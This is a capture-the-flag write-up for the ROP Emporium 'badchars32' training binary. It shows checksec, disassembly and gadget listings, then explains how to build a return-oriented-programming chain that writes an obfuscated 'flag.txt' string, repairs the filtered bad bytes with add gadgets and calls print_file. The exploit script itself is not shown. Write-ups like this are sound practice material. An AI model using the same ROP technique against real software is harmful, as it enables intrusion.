## Binary Information
- `./badchars32` told us the badcharacters are `x`, `g`, `a`, `.`. These characters are not allowed to contain in the payload. If it presented the exploit won't work.
```
└─$ ./badchars32 
badchars by ROP Emporium
x86

badchars are: 'x', 'g', 'a', '.'
> 
```
- `file` shows that this is 32-bit binary.
```
└─$ file ./badchars32
./badchars32: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=48ae8ea56ad3b3ef64444a622db86aa4f0f26b7d, not stripped
```
- `pwn checksec`
```
└─$ pwn checksec ./badchars32
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found     # Able to perform buffer overflow without without canary leak need.
    NX:         NX enabled          # Can not execute program on the stack.
    PIE:        No PIE (0x8048000)  # Binary address was not change.
    RUNPATH:    b'.'
    Stripped:   No
```
- `ghidra` to decompiled `badchars32`. We see that `main` called `pwnme`. `pwnme` and `print_file` was imported from given libc.

![main](./images/main.png)

Let's see how `pwnme` can prevent normal exploitation like we've done in `write432`. Decompiled the given libc using `ghidra` and take a look how `pwnme` work.
Like in the x86_64, it loop through our payload, compare byte by byte to check whether the payload contains `x`, `g`, `a`, `.`. If it contains, the program will replace that byte with `-0x15` or `\xeb`.

![pwnme](./images/pwnme.png)

Let's try running `try.py` which act like the same thing as `exploit.py` in `write432` challenge. It write `flag.txt` then call `print_file` immediately. Here is a result which is fail.

![fail](./images/fail.png)

- `objdump` show us `print_file` at plt and interesting gadget. In the `<usefulGadget>` there are one gadget that we can used to write the data and three gadget for modifying one byte of data. 
Note: There is `print_file` entry in plt because `<usefulFunction>` called it, eventhough it was not really executed in normal program.
```
080483d0 <print_file@plt>:

08048543 <usefulGadgets>:
 8048543:       00 5d 00                add    BYTE PTR [ebp+0x0],bl
 8048546:       c3                      ret
 8048547:       30 5d 00                xor    BYTE PTR [ebp+0x0],bl
 804854a:       c3                      ret
 804854b:       28 5d 00                sub    BYTE PTR [ebp+0x0],bl
 804854e:       c3                      ret
 804854f:       89 37                   mov    DWORD PTR [edi],esi
 8048551:       c3                      ret
```
As you can see, the above gadget deal with `ebp`, `ebx`, `edi` and `esi` so we need to find other gadget to set these register.
- `ROPgadget`
```
0x0804839d : pop ebx ; ret
0x080485bb : pop ebp ; ret
0x080485b9 : pop esi ; pop edi ; pop ebp ; ret
```

- `gdb` to see where we should write the `flag.txt` string.
```
pwndbg> x/3gx 0x0804a020
0x804a020 <completed.7283>:     0x0000000000000000      0x0000000000000000
0x804a030:      0x0000000000000000
```
Now we have all the component for rop chain.
- `0x8048543`: modify one byte of data by add.
- `0x804854f`: write 4 bytes of data.
- `0x804839d`: pop_ebx
- `0x80485bb`: pop_ebp
- `0x80485b9`: pop_esi_pdi_ebp
- `0x804a030`: bss

## Exploit
To get the flag, we have to avoid the bad characters by replaced it with the valid byte. After that, modify those byte using `add` byte by byte to get the `flag.txt` string in final. Lastly, call `print_file` with the address where `flag.txt` was as a first argument to get the flag.

In the exploit script, I write the the string by replaced the bad character's position with its value minus 1. Then modified those positon by adding by 1 to get the `flag.txt` string and then call `print_file`.

I also code the helper function to generate the payload for modify the character.

The character should go like this when ran exploit script.

![first](./images/first_part.png)

![second](./images/second_part.png)

![a](./images/a.png)

![g](./images/g.png)

![dot](./images/dot.png)

![x](./images/x.png)

Finally, here is the result.

![result](./images/result.png)